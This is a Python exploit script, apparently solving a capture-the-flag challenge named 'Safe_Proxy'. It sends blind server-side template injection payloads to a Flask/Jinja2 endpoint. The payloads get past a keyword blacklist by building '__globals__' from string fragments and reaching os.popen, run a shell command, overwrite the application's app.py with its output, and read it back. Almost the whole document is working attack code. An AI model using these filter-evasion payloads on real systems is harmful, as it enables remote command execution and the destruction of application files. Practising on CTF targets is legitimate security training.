#!/usr/bin/env python3
# Safe_Proxy：无回显 SSTI，把命令输出写进 app.py 再用 GET / 读回
import sys
import urllib.parse

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else 'http://TARGET:5000'
CMD = sys.argv[2] if len(sys.argv) > 2 else 'cat /flag'

def get_source():
    r = requests.get(BASE + '/', timeout=5)
    return r.text

def fire(payload: str):
    data = {'code': payload}
    r = requests.post(BASE + '/', data=data, timeout=10)
    return r.status_code, r.text

if __name__ == '__main__':
    print('[1] GET / 取源码')
    src = get_source()
    print(src[:800])

    # 黑名单: __ import os sys eval subprocess popen system \r \n
    # 下划线用 'x'*2 拼接，模块名用 g.pop 动态取
    payloads = [
        # 直接覆盖源文件
        "{%print lipsum|attr('_'*2+'globals'+'_'*2)|attr('get')('o'+'s')|attr('popen')('" + CMD + " > app.py')|attr('read')()%}",
        # g.pop 变体
        "{%print g.pop('_'*2+'globals'+'_'*2).pop('o'+'s').popen('" + CMD + " > app.py').read()%}",
    ]
    for p in payloads:
        print('[2] try payload:', p[:120])
        print('   ->', fire(p))

    print('[3] GET / 读回源码找 flag')
    print(get_source()[:3000])
